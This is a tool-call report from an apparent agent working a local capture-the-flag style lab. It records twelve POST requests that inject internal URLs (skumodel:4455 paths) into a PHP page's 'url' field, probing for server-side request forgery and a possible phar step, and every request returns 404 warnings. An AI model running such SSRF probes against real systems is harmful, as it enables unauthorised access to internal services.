# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N5j7zlraC5YfWq1FxYyGJp8a6j
- **Identifier**: sweep_bare_endpoints_4455

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    url: http://skumodel:4455{{params(p)}}
fuzztag: true
https: auto
identifier: ""
max-body-size: 0
max-requests: 12
method: POST
query: {}
redirect-times: 3
regexp-match: Phar file not found|"status"
runtime_id: a14c7aab-d970-45dd-8dce-f4f98cfef542
timeout: 15
url: http://127.0.0.1:8081/sku_url.php
variables:
    p:
        - /read
        - /write
        - /transfer
        - /validation
        - /process
        - /phar
        - /blob
        - /data
        - /upload
        - /file
        - /list
        - /all
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 777,
      "duration_ms": 49,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Phar file not found|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 39\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fread",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 289,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:54:20 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 777\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/read): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/read\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-2601248327.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 975,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 779,
      "duration_ms": 46,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Phar file not found|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 40\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fwrite",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 290,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:54:20 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 779\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/write): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/write\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1740187398.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 977,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 785,
      "duration_ms": 52,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Phar file not found|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 43\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Ftransfer",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 293,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:54:20 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 785\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/transfer): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/transfer\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1035603394.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 983,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 789,
      "duration_ms": 45,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Phar file not found|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 45\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fvalidation",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 295,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:54:20 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 789\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/validation): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/validation\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-3624429016.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 987,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 783,
      "duration_ms": 23,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Phar file not found|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 42\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fprocess",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 292,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:54:20 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 783\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/process): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/process\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1452663801.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 981,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 777,
      "duration_ms": 21,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Phar file not found|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 39\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fphar",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 289,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:54:20 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 777\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/phar): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/phar\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-2378368293.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 975,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 777,
      "duration_ms": 26,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Phar file not found|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 39\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fblob",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 289,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:54:20 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 777\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/blob): Failed to open stream: HTTP request failed! HTTP/

... [truncated 3695 tokens, 44176 bytes and 676 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

3cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/file\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-1785330297.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 975,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 777,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 11,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Phar file not found|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 39\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Flist",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 289,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:54:20 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 777\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/list): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/list\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-2372173559.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 975,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 775,
      "duration_ms": 19,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 12,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Phar file not found|\"status\"",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 38\r\n\r\nurl=http%3A%2F%2Fskumodel%3A4455%2Fall",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 288,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sun, 06 Dec 2026 07:54:20 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 775\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/all): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://skumodel:4455/all\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.18.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-3532026500.txt",
      "response_preview": "",
      "response_received": true,
      "response_size": 973,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-results-2513053192.txt",
  "request_completed_count": 12,
  "request_count": 12,
  "request_sent_count": 12,
  "response_received_count": 12,
  "status_code_distribution": {
    "200": 12
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 12 requests, concurrent=5 ===
[info] [5/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=783 bytes, duration=23ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=789 bytes, duration=45ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=779 bytes, duration=46ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=777 bytes, duration=49ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=785 bytes, duration=52ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=777 bytes, duration=21ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=777 bytes, duration=19ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=777 bytes, duration=26ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [9/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=781 bytes, duration=24ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [10/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=777 bytes, duration=22ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [12/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=775 bytes, duration=19ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [11/12] http://127.0.0.1:8081/sku_url.php -> status=200, body=777 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-results-2513053192.txt
[info] === Batch Request Summary ===
Total: 12, Sent: 12, Responses: 12, Filtered: 0, Transport errors: 0
Status distribution: map[200:12]

--- Request #1 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 777 bytes
Duration: 49ms
request #1 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 39

url=http%3A%2F%2Fskumodel%3A4455%2Fread
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-153746_pid1470107/temp/http-response-2601248327.txt
Regexp Match: not found

--- Request #2 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 779 bytes
Duration: 46ms
request #2 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
